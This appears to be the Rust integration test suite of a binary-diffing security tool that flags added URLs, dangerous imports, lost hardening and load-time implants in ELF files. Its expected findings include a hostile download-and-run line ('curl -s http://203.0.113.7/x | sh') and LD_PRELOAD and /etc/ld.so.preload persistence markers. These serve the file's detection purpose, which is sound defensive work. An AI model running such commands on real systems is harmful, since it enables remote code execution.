//! Runs the built binary on fixture pairs made by `tests/fixtures/build.sh`.

use std::path::PathBuf;
use std::process::{Command, Output};

const ARCHES: [&str; 2] = ["x86_64", "aarch64"];

fn fixtures() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/bin")
}

fn xray(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_xray"))
        .args(args)
        .output()
        .unwrap()
}

fn diff(arch: &str, case: &str, extra: &[&str]) -> String {
    let dir = fixtures().join(arch).join(case);
    let (old, new) = (dir.join("old"), dir.join("new"));
    let mut args = vec!["diff", old.to_str().unwrap(), new.to_str().unwrap()];
    args.extend(extra);
    let out = xray(&args);
    assert!(out.status.success(), "{arch}/{case}: {out:?}");
    String::from_utf8(out.stdout).unwrap()
}

/// The `kind value` of every finding, in the main list and in the lower section.
fn listed(arch: &str, case: &str) -> (Vec<String>, Vec<String>) {
    let out = diff(arch, case, &[]);
    let (mut main, mut low) = (Vec::new(), Vec::new());
    let mut section = None;
    for line in out.lines() {
        if line.starts_with("New in") {
            section = Some(&mut main);
        } else if line.starts_with("Unreferenced or not") {
            section = Some(&mut low);
        } else if !line.starts_with("  ") {
            section = None;
        } else if !line.starts_with("      ")
            && line.trim() != "Also new:"
            && let Some(list) = section.as_deref_mut()
        {
            let line = line.split("  [").next().unwrap();
            let line = line.split(" at 0x").next().unwrap();
            list.push(line.split_whitespace().collect::<Vec<_>>().join(" "));
        }
    }
    (main, low)
}

/// Every finding, whichever section it is in.
fn findings(arch: &str, case: &str) -> Vec<String> {
    let (main, low) = listed(arch, case);
    main.into_iter().chain(low).collect()
}

#[test]
fn each_pair_reports_exactly_what_was_added() {
    let cases: &[(&str, &[&str])] = &[
        ("url", &["url https://collector.example.net/v1/upload"]),
        ("ip", &["ip-address 203.0.113.7"]),
        ("path", &["file-path /etc/ld.so.preload"]),
        (
            "env",
            &[
                "env-var LD_PRELOAD",
                "env-var SCAN_MARKER",
                "env-var WRAPPED_TOKEN",
            ],
        ),
        (
            "command",
            &[
                "url http://203.0.113.7/x",
                "ip-address 203.0.113.7",
                "shell-command curl -s http://203.0.113.7/x | sh",
            ],
        ),
        ("network", &["import socket", "import connect"]),
        ("process", &["import execve"]),
        ("filesystem", &["import unlink"]),
        ("privileges", &["import setuid"]),
        ("dlopen", &["import dlopen", "import dlsym"]),
        ("mprotect", &["import mprotect"]),
        ("needed", &["library libextra.so.1"]),
        ("runpath", &["runpath /opt/extra/lib"]),
        ("relro", &["hardening RELRO full -> none"]),
        (
            "bindnow",
            &["hardening RELRO full -> partial", "hardening BIND_NOW lost"],
        ),
        ("execstack", &["hardening non-executable stack lost"]),
        ("stackprotector", &["hardening stack protector lost"]),
        ("pie", &["hardening PIE lost"]),
        ("initarray", &["load-time-code init_array implant"]),
        (
            "initarray-stripped",
            &[
                "load-time-code init_array unnamed function",
                "load-time-code init_array unnamed function",
            ],
        ),
        ("ifunc", &["load-time-code ifunc dispatch"]),
        ("nochange", &[]),
        ("rebuild", &[]),
    ];
    for arch in ARCHES {
        for (case, expected) in cases {
            assert_eq!(findings(arch, case), *expected, "{arch}/{case}");
        }
    }
}

#[test]
fn nothing_disappears_silently() {
    let out = diff("x86_64", "rebuild", &["--verbose"]);
    for line in [
        "/usr/share/demo-1.3.0/data  version-number (old: /usr/share/demo-1.2.0/data)",
        "https://example.com/docs/1.3.0/guide  version-number",
        "/build/demo-1.3.0/src/report.c  build-path",
        "__memcpy_chk  libc-alias (old: memcpy)",
    ] {
        assert!(out.contains(line), "missing {line:?} in:\n{out}");
    }
}

#[test]
fn the_noise_filter_can_be_turned_off() {
    let out = diff("x86_64", "rebuild", &["--no-noise-filter"]);
    for value in ["__memcpy_chk", "/usr/share/demo-1.3.0/data", "report.c"] {
        assert!(out.contains(value), "{value}: {out}");
    }
}

#[test]
fn a_name_nothing_reads_is_listed_as_noise() {
    for arch in ARCHES {
        let out = diff(arch, "env", &["--verbose"]);
        assert!(
            out.contains("ENABLE_SESSION  environment-not-read"),
            "{arch}: {out}"
        );
        let raw = diff(arch, "env", &["--no-noise-filter"]);
        assert!(raw.contains("env-var         ENABLE_SESSION"), "{raw}");
    }
}

#[test]
fn json_carries_value_section_and_offset() {
    let out = diff("aarch64", "url", &["--format", "json"]);
    assert!(out.starts_with("{\"findings\":[{\"kind\":\"url\""), "{out}");
    for part in [
        "\"section\":\".rodata\"",
        "\"offset\":",
        "\"limitations\":[",
    ] {
        assert!(out.contains(part), "{out}");
    }
}

#[test]
fn findings_name_the_section_they_came_from() {
    for (case, place) in [
        ("network", "[.dynsym @ 0x"),
        ("needed", "[.dynamic @ 0x"),
        ("initarray", "[.init_array @ 0x"),
        ("relro", "[program headers @ 0x"),
    ] {
        let out = diff("x86_64", case, &[]);
        assert!(out.contains(place), "{case}: {out}");
    }
}

#[test]
fn unreadable_inputs_fail_with_status_2() {
    let good = fixtures().join("x86_64/url/old");
    let good = good.to_str().unwrap();
    let source = concat!(env!("CARGO_MANIFEST_DIR"), "/Cargo.toml");
    for bad in ["/dev/null", "/nonexistent", source] {
        let out = xray(&["diff", good, bad]);
        assert_eq!(out.status.code(), Some(2), "{bad}: {out:?}");
    }
    let out = xray(&["diff", good, good, "--max-size", "0"]);
    assert_eq!(out.status.code(), Some(2));
}

/// Not a substitute for fuzzing: cut and corrupt real files and require that
/// parsing returns, without panicking, for every variant.
#[test]
fn damaged_files_do_not_panic() {
    let paths = ARCHES.map(|a| fixtures().join(a).join("ifunc/new"));
    for path in paths {
        let data = std::fs::read(path).unwrap();
        let wanted = ["socket", "write", "fopen"].map(str::to_owned).into();
        for end in (0..data.len()).step_by(7) {
            let _ = xray::parse::parse(&data[..end]);
            let _ = xray::parse::reach(&data[..end], &wanted, None);
        }
        for at in 0..data.len() {
            let mut copy = data.clone();
            for value in [0x00, 0x01, 0x7f, 0x80, 0xff] {
                copy[at] = value;
                let _ = xray::parse::parse(&copy);
            }
            let _ = xray::parse::reach(&copy, &wanted, None);
        }
    }
}

/// Run with a policy written for this test; returns the exit status and output.
fn gated(arch: &str, case: &str, policy: &str, extra: &[&str]) -> (i32, String) {
    let file = std::env::temp_dir().join(format!(
        "xray-test-{}-{arch}-{case}-{:?}",
        std::process::id(),
        std::thread::current().id()
    ));
    std::fs::write(&file, policy).unwrap();
    let dir = fixtures().join(arch).join(case);
    let (old, new) = (dir.join("old"), dir.join("new"));
    let mut args = vec!["diff", old.to_str().unwrap(), new.to_str().unwrap()];
    args.extend(["--policy", file.to_str().unwrap()]);
    args.extend(extra);
    let out = xray(&args);
    std::fs::remove_file(file).unwrap();
    let text = [out.stdout, out.stderr].concat();
    (out.status.code().unwrap(), String::from_utf8(text).unwrap())
}

#[test]
fn accept_lines_survive_moved_code() {
    for arch in ARCHES {
        let (code, lines) = gated(arch, "initarray", "", &["--format", "accept"]);
        assert_eq!(code, 1, "{lines}");
        assert_eq!(lines, "accept load-time-code \"init_array implant\" \"\"\n");
        let (code, error) = gated(arch, "initarray", &lines, &[]);
        assert!(code == 2 && error.contains("needs a reason"), "{error}");

        let policy = lines.replace("\"\"", "\"reviewed\"");
        for case in ["initarray", "moved"] {
            let (code, out) = gated(arch, case, &policy, &["--verbose"]);
            assert_eq!(code, 0, "{arch}/{case}: {out}");
            assert!(out.contains("accepted: reviewed"), "{out}");
        }
    }
}

#[test]
fn only_what_exceeds_the_policy_fails() {
    let policy = "expect capability network\n";
    assert_eq!(gated("x86_64", "network", policy, &[]).0, 0);
    let (code, out) = gated("x86_64", "process", policy, &[]);
    assert!(code == 1 && out.contains("execve"), "{out}");
    assert_eq!(gated("x86_64", "nochange", "", &[]).0, 0);
}

#[test]
fn fail_on_limits_failure_to_a_capability() {
    let dir = fixtures().join("x86_64/network");
    let (old, new) = (dir.join("old"), dir.join("new"));
    let run = |extra: &[&str]| {
        let mut args = vec!["diff", old.to_str().unwrap(), new.to_str().unwrap()];
        args.extend(extra);
        xray(&args).status.code()
    };
    assert_eq!(run(&[]), Some(0));
    assert_eq!(run(&["--fail-on", "network"]), Some(1));
    assert_eq!(run(&["--fail-on", "privileges"]), Some(0));
    assert_eq!(run(&["--fail-on", "privileges,network"]), Some(1));
    assert_eq!(run(&["--fail-on", "netwrok"]), Some(2));
}

#[test]
fn each_blind_spot_is_detected_when_it_appears() {
    let cases = [
        ("syscall", "direct-syscall"),
        ("writable", "writable-code"),
        ("packed", "high-entropy:.rodata"),
        ("noheaders", "no-section-headers"),
        ("static", "static-linking"),
    ];
    for arch in ARCHES {
        for (case, key) in cases {
            let marked = format!("  {key} (new): ");
            let out = diff(arch, case, &[]);
            assert!(out.contains(&marked), "{arch}/{case}: {out}");
            let (code, out) = gated(arch, case, "", &[]);
            assert_eq!(code, 1, "{arch}/{case}: {out}");
            let accept = format!("accept blind-spot \"{key}\" \"reviewed\"\n");
            let (_, out) = gated(arch, case, &accept, &[]);
            assert!(out.contains(&format!("  {key} (accepted)")), "{out}");
        }
        assert!(!diff(arch, "nochange", &[]).contains("Blind spots"));
    }
}

#[test]
fn strings_are_still_read_without_section_headers() {
    for arch in ARCHES {
        let out = diff(arch, "noheaders", &[]);
        assert!(
            out.contains("collector.example.net/v1/upload  [(segment)"),
            "{out}"
        );
    }
}

/// The lines under one finding that say who references it.
fn users(out: &str, finding: &str) -> Vec<String> {
    out.lines()
        .skip_while(|l| {
            let words: Vec<_> = l.split("  [").next().unwrap().split_whitespace().collect();
            !l.starts_with("  ") || words.join(" ") != finding
        })
        .skip(1)
        .take_while(|l| l.starts_with("      "))
        .map(|l| l.trim().to_owned())
        .collect()
}

#[test]
fn users_and_call_paths_are_named() {
    for arch in ARCHES {
        for case in ["reach", "reach-noplt"] {
            let out = diff(arch, case, &[]);
            let chain = "used by leaf, from export: send_report -> middle -> leaf";
            for finding in ["import connect", "url https://reach.example.net/upload"] {
                assert_eq!(users(&out, finding), [chain], "{arch}/{case}: {out}");
            }
            for finding in ["import getenv", "env-var BOOT_TOKEN"] {
                assert_eq!(users(&out, finding), ["used by boot, from load-time: boot"]);
            }
            assert_eq!(
                users(&out, "import system"),
                [
                    "used by dispatch, from export: dispatch",
                    "used by hidden, only through a pointer (indirect call, unresolved): hidden",
                ],
                "{arch}/{case}: {out}"
            );
            assert_eq!(
                users(&out, "url https://mirror-b.example.net/"),
                ["also stored in data; which code reads it there is not resolved"]
            );
        }
    }
}

#[test]
fn stripped_files_keep_paths_through_the_unwind_table() {
    for arch in ARCHES {
        let out = diff(arch, "reach-stripped", &[]);
        let lines = users(&out, "import connect");
        assert_eq!(lines.len(), 1, "{arch}: {out}");
        assert!(
            lines[0].contains("from export: send_report -> fn@0x"),
            "{arch}: {out}"
        );
    }
}

#[test]
fn fixed_position_executables_are_traced_from_their_entry() {
    for arch in ARCHES {
        let out = diff(arch, "fixed", &[]);
        assert_eq!(
            users(&out, "file-path /etc/fixed/secret")[..1],
            ["used by announce, from entry point: _start -> announce"],
            "{arch}: {out}"
        );
    }
}

/// Inputs found by fuzzing that once panicked.
#[test]
fn fuzz_regressions_do_not_panic() {
    let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/regressions");
    let old = fixtures().join("x86_64/nochange/old");
    for entry in std::fs::read_dir(dir).unwrap() {
        let path = entry.unwrap().path();
        let data = std::fs::read(&path).unwrap();
        // Trace every string, whatever the diff against a real file would pick.
        let facts = xray::parse::parse(&data).unwrap();
        let targets: Vec<_> = facts
            .strings
            .iter()
            .map(|s| xray::model::Target::Strings(vec![s.offset]))
            .collect();
        xray::parse::trace(&data, &targets).unwrap();
        // Either a report or a refusal, never a crash.
        let status = xray(&["diff", old.to_str().unwrap(), path.to_str().unwrap()]).status;
        assert!(matches!(status.code(), Some(0 | 2)), "{path:?}: {status}");
    }
}

#[test]
fn strings_without_a_matching_call_are_listed_lower_not_dropped() {
    for arch in ARCHES {
        let (main, low) = listed(arch, "sinks");
        // Reaching a call that takes that kind of string, directly, through a
        // wrapper, or through a pointer where no route can be shown.
        for kept in [
            "url https://api.example.net/v1",
            "file-path /var/lib/demo/direct",
            "file-path /var/lib/demo/wrapped",
            "file-path /var/lib/demo/indirect",
            "shell-command curl -s http://203.0.113.7/x | sh",
        ] {
            assert!(main.iter().any(|m| m == kept), "{arch}: {kept}: {main:?}");
        }
        let mut low_sorted = low.clone();
        low_sorted.sort();
        assert_eq!(
            low_sorted,
            [
                "file-path /opt/demo/unused-path",
                "file-path /var/lib/demo/only-printed",
                "ip-address 198.51.100.9",
                "url https://docs.example.net/help",
            ],
            "{arch}"
        );
        assert_eq!(main.len(), 7, "{arch}: {main:?}");
    }
}

#[test]
fn a_lower_string_says_why_in_text_and_json() {
    for arch in ARCHES {
        let out = diff(arch, "sinks", &[]);
        assert!(out.contains("Unreferenced or not reaching a matching call (4):"));
        assert_eq!(
            users(&out, "file-path /opt/demo/unused-path"),
            ["no reference found in the code"],
            "{arch}"
        );
        assert!(
            users(&out, "file-path /var/lib/demo/only-printed")[1]
                .starts_with("no direct-call route")
        );
        let json = diff(arch, "sinks", &["--format", "json"]);
        assert_eq!(
            json.matches("\"demoted\":\"no-matching-call\"").count(),
            3,
            "{arch}"
        );
        assert_eq!(
            json.matches("\"demoted\":\"unreferenced\"").count(),
            1,
            "{arch}"
        );
        assert_eq!(json.matches("\"demoted\":null").count(), 7, "{arch}");
    }
}

#[test]
fn a_lower_string_still_counts_for_fail_on_and_the_policy() {
    for arch in ARCHES {
        let dir = fixtures().join(arch).join("sinks");
        let (old, new) = (dir.join("old"), dir.join("new"));
        let run = |extra: &[&str]| {
            let mut args = vec!["diff", old.to_str().unwrap(), new.to_str().unwrap()];
            args.extend(extra);
            xray(&args)
        };
        // Nothing is accepted, so every finding fails, the lower ones too.
        let policy = std::env::temp_dir().join(format!("xray-sinks-{arch}.policy"));
        std::fs::write(&policy, "").unwrap();
        let out = run(&["--policy", policy.to_str().unwrap(), "--format", "json"]);
        std::fs::remove_file(&policy).unwrap();
        assert_eq!(out.status.code(), Some(1), "{arch}");
        let json = String::from_utf8(out.stdout).unwrap();
        assert_eq!(json.matches("\"fails\":true").count(), 11, "{arch}");
    }
}

/// The `value` of every `reach` finding, from JSON.
fn reached(arch: &str, case: &str) -> Vec<String> {
    let json = diff(arch, case, &["--format", "json"]);
    json.split("{\"kind\":\"reach\",\"value\":\"")
        .skip(1)
        .map(|rest| rest.split('"').next().unwrap().to_owned())
        .collect()
}

#[test]
fn an_export_that_newly_reaches_an_old_import_is_reported() {
    for arch in ARCHES {
        // `getrandom` is imported in both files but no export gains it, and the
        // weak `getenv` is never followed.
        assert_eq!(
            reached(arch, "newreach"),
            ["connect", "fopen", "socket"],
            "{arch}"
        );
        let out = diff(arch, "newreach", &[]);
        assert!(
            out.contains("connect  [.dynsym @ 0x2a8] (network) - now reachable from 1 export by direct calls: send_data; path: send_data -> helper -> connect"),
            "{arch}: {out}"
        );
        // Nothing here is a new import or a string, so only these are listed.
        assert!(out.contains("New in the second file (3):"), "{arch}: {out}");
        assert!(
            !out.contains("getrandom") && !out.contains("getenv"),
            "{out}"
        );
    }
}

#[test]
fn a_change_of_compiler_flags_alone_reaches_nothing() {
    for arch in ARCHES {
        assert_eq!(reached(arch, "flagsonly"), Vec::<String>::new(), "{arch}");
        assert_eq!(reached(arch, "nochange"), Vec::<String>::new(), "{arch}");
    }
}

#[test]
fn a_wide_gain_is_labelled_lower_priority_not_hidden() {
    for arch in ARCHES {
        assert_eq!(reached(arch, "widereach"), ["write"], "{arch}");
        let out = diff(arch, "widereach", &[]);
        assert!(
            out.contains("lower priority: now reachable from 12 of 13 exports"),
            "{arch}: {out}"
        );
        let json = diff(arch, "widereach", &["--format", "json"]);
        assert!(json.contains("\"wide\":true"), "{arch}: {json}");
        let json = diff(arch, "newreach", &["--format", "json"]);
        assert!(!json.contains("\"wide\":true"), "{arch}: {json}");
    }
}

#[test]
fn reach_findings_follow_the_policy_and_fail_on_like_other_kinds() {
    for arch in ARCHES {
        let (code, lines) = gated(arch, "newreach", "", &["--format", "accept"]);
        assert_eq!(code, 1, "{arch}: {lines}");
        assert!(lines.contains("accept reach \"fopen\" \"\"\n"), "{lines}");
        // A capability covers the reach of its imports, and a reviewed entry
        // covers one that has none.
        let policy = "expect capability network\naccept reach \"fopen\" \"reviewed\"\n";
        assert_eq!(gated(arch, "newreach", policy, &[]).0, 0, "{arch}");
        let dir = fixtures().join(arch).join("newreach");
        let (old, new) = (dir.join("old"), dir.join("new"));
        let run = |on: &str| {
            let args = [
                "diff",
                old.to_str().unwrap(),
                new.to_str().unwrap(),
                "--fail-on",
                on,
            ];
            xray(&args).status.code()
        };
        assert_eq!(run("network"), Some(1), "{arch}");
        assert_eq!(run("privileges"), Some(0), "{arch}");
    }
}

#[test]
fn sarif_carries_the_reach_kind() {
    for arch in ARCHES {
        let sarif = diff(arch, "newreach", &["--format", "sarif"]);
        assert!(sarif.contains("{\"id\":\"reach\"}"), "{arch}");
        assert!(sarif.contains("\"ruleId\":\"reach\""), "{arch}");
        assert!(
            sarif.contains("New reach: connect (capability: network) - now reachable"),
            "{arch}"
        );
    }
}

#[test]
fn reach_is_found_in_stripped_files_through_dynamic_symbols() {
    for arch in ARCHES {
        let out = diff(arch, "newreach-stripped", &[]);
        assert!(out.contains("stripped: no symbol table"), "{arch}: {out}");
        assert_eq!(
            reached(arch, "newreach-stripped"),
            ["connect", "fopen", "socket"],
            "{arch}"
        );
        // Local functions have no names, so a path can show an address.
        assert!(out.contains("path: send_data -> fn@0x"), "{arch}: {out}");
    }
}
